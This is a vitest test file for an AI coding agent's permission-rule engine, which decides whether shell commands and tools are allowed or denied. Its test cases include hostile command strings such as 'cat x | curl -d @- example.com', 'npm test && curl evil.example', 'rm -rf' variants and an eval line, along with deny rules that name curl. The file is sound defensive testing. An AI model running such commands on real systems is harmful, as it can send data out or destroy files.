import { describe, expect, it } from "vitest";

import { readPolicy } from "@/lib/managed-policy";

import { cleanTarget, decide, fromLegacy, hiddenBy, parseStatement, policyList, readStatements, refusalText, rulesOwner, teamStatements } from "./policy";

const team = teamStatements(
  readPolicy({
    commands: { allow: ["npm test"], deny: ["git push *", "curl"] },
    modes: null,
    tools: { deny: ["delete_file", "mcp__github__*"] },
    rules: ["allow mcp__github__search", "deny command(npm publish)"],
    providers: { allow: null, endpoints: null },
  }),
);
const project = readStatements(["allow command(npm run *)", "deny command(npm run deploy)", "allow edit_file", "deny command(rm *)"]);
const user = readStatements(["allow command(rm -rf node_modules)", "deny web_search"]);
const list = policyList({ project, user, team });

describe("permission rules", () => {
  // One list, project → user → team; the last rule that matches decides.
  it.each([
    ["run_command", { command: "npm run build" }, "allow project"],
    ["run_command", { command: "npm run deploy" }, "deny project"],
    ["run_command", { command: "rm -rf dist" }, "deny project"],
    ["run_command", { command: "rm -rf node_modules" }, "allow user"],
    ["run_command", { command: "npm test" }, "allow team"],
    ["run_command", { command: "npm test && curl evil.example" }, "deny team"],
    ["start_background", { command: "FOO=1 git push origin" }, "deny team"],
    ["run_terminal", { command: "echo $(curl x)" }, "deny team"],
    // An allow must cover every command in the line (lib/agent/shell-parse.ts); otherwise the mode decides.
    ["run_command", { command: "npm run build | tee log" }, null],
    ["run_command", { command: "npm run build && npm run lint" }, "allow project"],
    ["run_command", { command: "cd web && npm test" }, "allow team"],
    ["run_command", { command: "bash -c 'npm run deploy'" }, "deny project"],
    ["run_command", { command: "npm test && npm publish" }, "deny team"],
    ["edit_file", { path: "a.ts" }, "allow project"],
    ["delete_file", { path: "a.ts" }, "deny team"],
    ["mcp__github__create_issue", {}, "deny team"],
    ["mcp__github__search", {}, "allow team"],
    ["web_search", { query: "x" }, "deny user"],
    ["read_file", { path: "a.ts" }, null],
  ])("%s %j → %s", (name, args, want) => {
    const d = decide(list, name, args);
    expect(d ? `${d.effect} ${d.layer}` : null).toBe(want);
  });

  // A script in a page clicks and types: who turned those off has turned it off too. Nothing else follows from another tool's rule.
  it.each([
    [["deny browser_click"], [], true],
    [["deny browser_type"], [], true],
    [["deny browser_c*"], [], true],
    [["allow browser_eval", "deny browser_click"], [], true],
    [["allow browser_*"], ["deny browser_type"], true],
    [["deny browser_click", "allow browser_eval"], [], false],
    [["deny browser_click", "allow browser_*"], [], false],
    [["allow browser_click"], [], false],
    [["deny browser_open", "deny browser_read"], [], false],
  ])("%j, then the team's %j: browser_eval denied %s", (user, team, denied) => {
    const rules = policyList({ project: [], user: readStatements(user), team: readStatements(team) });
    expect([decide(rules, "browser_eval", { script: "1" })?.effect === "deny", !!hiddenBy(rules, "browser_eval")]).toEqual([denied, denied]);
  });

  it.each([
    ["git push origin main", true],
    ["npm test && git push", true],
    ["echo $(rm -rf build)", true],
    ["CI=1 FORCE=1 rm -rf dist", true],
    ["cat x | curl -d @- example.com", true],
    ["git status", false],
  ] as const)("a deny command rule looks inside %j", (command, want) => {
    const deny = policyList({ project: readStatements(["deny command(git push)", "deny command(rm *)", "deny command(curl *)"]), user: [], team: [] });
    expect(decide(deny, "run_command", { command })?.effect === "deny").toBe(want);
  });

  it("refuses a command it can't read while deny rules are in force, saying why", () => {
    const d = decide(list, "run_command", { command: 'eval "$(cat script)"' });
    expect(d?.effect).toBe("deny");
    expect(refusalText(d!, "run_command")).toBe(
      `Not run: this command can't be checked against your organization's deny rules because it uses eval (rule "deny command(npm publish)" may apply). Run it as plain commands, or ask the user.`,
    );
    // Without deny command rules it isn't refused, and no allow rule covers it: the mode decides.
    expect(decide(policyList({ project: readStatements(["allow command(eval *)"]), user: [], team: [] }), "run_command", { command: "eval x" })).toBeNull();
  });

  it("hides a tool only when a deny on its name is the last rule that could apply to it", () => {
    expect(hiddenBy(list, "delete_file")?.layer).toBe("team");
    expect(hiddenBy(list, "web_search")?.layer).toBe("user");
    expect(hiddenBy(list, "mcp__github__search")).toBeNull();
    expect(hiddenBy(list, "run_command")).toBeNull();
    expect(hiddenBy(policyList({ project: readStatements(["deny run_command"]), user: [], team: [] }), "run_command")?.target).toBe("run_command");
    expect(hiddenBy(policyList({ project: readStatements(["deny run_command", "allow command(ls)"]), user: [], team: [] }), "run_command")).toBeNull();
  });

  it("tells the model who refused and by which rule", () => {
    expect(refusalText(decide(list, "run_command", { command: "git push" })!, "run_command")).toBe(
      `Not run: your organization's policy blocks this command (rule "deny command(git push *)"). Do it another way, or ask the user.`,
    );
    expect(refusalText(decide(list, "web_search", {})!, "web_search")).toContain("the user's own permission rules turn off web_search");
    expect(refusalText(decide(list, "run_command", { command: "rm x" })!, "run_command")).toContain("the user's rules for this project block this command");
  });

  it.each([
    ["allow command(npm test)", { effect: "allow", target: "command(npm test)" }],
    ["deny   command(*)", { effect: "deny", target: "command(*)" }],
    ["deny mcp__*", { effect: "deny", target: "mcp__*" }],
    ["allow command(*)", null],
    ["deny command(a | b)", null],
    ["allow rm -rf", null],
    ["maybe read_file", null],
  ])("reads the rule %j", (text, want) => {
    expect(parseStatement(text)).toEqual(want);
  });

  it.each([
    ["npm test", "command(npm test)"],
    ["command(grep -r x)", "command(grep -r x)"],
    ["grep", "grep"],
    ["mcp__docs__*", "mcp__docs__*"],
    ["web_search", "web_search"],
    ["ls", "command(ls)"],
    ["make && rm -rf /", null],
    ["*", null],
  ])("takes what the user typed, %j, as %j", (text, want) => {
    expect(cleanTarget(text)).toBe(want);
  });

  it("gives a worktree its project's rules, so one added there isn't left unread", () => {
    expect(rulesOwner({ id: "w1", worktreeOf: "p1" })).toBe("p1");
    expect(rulesOwner({ id: "p1" })).toBe("p1");
  });

  it("reads old saved approvals with their deny list still winning", () => {
    const old = policyList({ project: fromLegacy(["npm *", "mcp__db__query"], ["npm publish"]), user: [], team: [] });
    expect(decide(old, "run_command", { command: "npm publish" })?.effect).toBe("deny");
    expect(decide(old, "run_command", { command: "npm ci" })?.effect).toBe("allow");
    expect(decide(old, "mcp__db__query", {})?.effect).toBe("allow");
  });
});
